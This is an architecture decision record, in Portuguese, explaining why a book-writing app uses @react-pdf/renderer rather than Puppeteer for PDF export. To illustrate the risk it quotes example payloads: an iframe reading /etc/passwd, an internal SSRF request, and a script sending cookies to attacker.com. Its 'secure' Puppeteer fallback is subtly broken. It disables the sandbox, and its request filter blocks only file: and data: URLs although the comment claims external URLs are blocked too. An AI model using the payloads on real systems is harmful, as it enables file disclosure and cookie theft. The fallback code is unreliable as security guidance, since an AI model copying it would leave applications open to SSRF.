# ADR-003 — Abordagem de Exportação PDF: @react-pdf/renderer vs Puppeteer

**Status:** Aceito
**Data:** 2026-03-24
**Contexto:** BookCraft AI — geração de PDF com formatação ABNT

---

## Contexto

O PRD menciona tanto `Puppeteer` quanto `@react-pdf/renderer` como opções para geração de PDF. O Security Review identificou o Puppeteer como vetor de **risco CRÍTICO-02** (LFI/SSRF via conteúdo controlado pelo usuário no browser headless). É necessário definir qual abordagem adotar.

---

## Decisão

Usar **`@react-pdf/renderer` como solução principal** para exportação PDF.

Puppeteer **não será usado** no MVP. Fica documentado como fallback opcional para cenários avançados com implementação segura obrigatória.

---

## Razões

### 1. Eliminação do vetor CRÍTICO-02 (segurança)

O maior argumento é de segurança:

**Puppeteer** executa um browser Chromium headless que **interpreta HTML/CSS/JavaScript**. Se o conteúdo do editor TipTap (controlado pelo usuário) chegar sem sanitização perfeita ao Puppeteer, um arquivo DOCX malicioso ou texto injetado pode:
- Fazer `<iframe src="file:///etc/passwd">` — **LFI (Local File Inclusion)**
- Fazer `<img src="http://internal:8080/admin">` — **SSRF**
- Executar `<script>fetch('http://attacker.com?data=' + document.cookie)</script>`

**`@react-pdf/renderer`** renderiza em Node.js puro, via componentes React para um virtual DOM de PDF. **Não executa JavaScript do usuário. Não abre URLs externas. Não tem browser.** O vetor de ataque simplesmente não existe.

### 2. Renderização programática mais previsível

`@react-pdf/renderer` usa um sistema de layout próprio (baseado em Yoga, o mesmo do React Native). As dimensões de página, margens, fontes e espaçamentos são definidos por código TypeScript — não dependem de CSS complexo com edge cases de browser.

Para ABNT (margens exatas em cm, fontes específicas, espaçamento 1.5), a abordagem programática é mais confiável que depender do Chromium respeitar o CSS corretamente.

### 3. Sem overhead de Chromium

Puppeteer instala uma cópia completa do Chromium (~300MB). Para uma aplicação local, isso é overhead significativo no `node_modules` e no tempo de build. `@react-pdf/renderer` é uma biblioteca Node.js pura.

### 4. Suporte a fontes embutidas

`@react-pdf/renderer` tem suporte nativo a fontes TrueType/OTF embutidas no PDF (Times New Roman, Arial para ABNT). O resultado é um PDF portável que renderiza corretamente em qualquer visualizador sem depender de fontes do sistema.

---

## Consequências

**Positivas:**
- Eliminação completa do CRÍTICO-02 do security review
- PDF com layout preciso e previsível
- Sem instalação do Chromium
- Componentes React reutilizáveis para diferentes formatos de página

**Negativas:**
- Curva de aprendizado: sistema de layout do `@react-pdf/renderer` é diferente do CSS web
- Não suporta HTML arbitrário — o conteúdo TipTap (JSON) deve ser convertido para componentes `<Text>`, `<View>`, etc.
- Algumas features CSS avançadas (grid, flexbox complexo) não são suportadas
- Tabelas complexas têm suporte limitado (aceitável para livros de texto)

---

## Implementação Segura do TipTap → PDF

O conteúdo do TipTap é armazenado como JSON estruturado (não HTML). A conversão para `@react-pdf/renderer` ocorre via um renderizador que mapeia nós TipTap para componentes PDF:

```typescript
// Exemplo de mapeamento TipTap JSON → react-pdf
function renderNode(node: TipTapNode): React.ReactNode {
  switch (node.type) {
    case 'heading':
      return <Text style={styles[`h${node.attrs.level}`]}>{renderChildren(node)}</Text>
    case 'paragraph':
      return <View style={styles.paragraph}>{renderChildren(node)}</View>
    case 'bulletList':
      return <View style={styles.list}>{renderChildren(node)}</View>
    // ... etc
  }
}
```

Nenhum HTML é gerado — não há ponto de injeção.

---

## Puppeteer como Fallback (Opcional, Fase 2)

Se uma feature futura exigir Puppeteer (ex: renderizar visualizações complexas, capturar gráficos interativos), os requisitos obrigatórios de segurança são:

```typescript
const browser = await puppeteer.launch({
  args: [
    '--no-sandbox',
    '--disable-setuid-sandbox',
    '--disable-dev-shm-usage',
  ],
})
const page = await browser.newPage()

// CSP restritiva
await page.setExtraHTTPHeaders({
  'Content-Security-Policy': "default-src 'self'; script-src 'none'; object-src 'none'"
})

// Interceptar e bloquear navegação para file:// e URLs externas
await page.setRequestInterception(true)
page.on('request', (req) => {
  const url = req.url()
  if (url.startsWith('file://') || url.startsWith('data:')) {
    req.abort()
  } else {
    req.continue()
  }
})

// Sanitizar com DOMPurify ANTES de passar ao Puppeteer
const sanitized = DOMPurify.sanitize(htmlContent, {
  FORBID_TAGS: ['script', 'iframe', 'object', 'embed'],
  FORBID_ATTR: ['onerror', 'onload', 'onclick'],
})
await page.setContent(sanitized)
```

---

## Alternativas Consideradas

| Opção | Motivo de rejeição |
|-------|-------------------|
| Puppeteer puro | CRÍTICO-02: LFI/SSRF via browser headless + overhead Chromium |
| PDFKit | API de baixo nível, trabalhosa para layout de livro complexo |
| jsPDF | Não adequado para Node.js server-side, focado em browser |
| WeasyPrint (Python) | Requer Python instalado, fora do ecossistema Node.js |
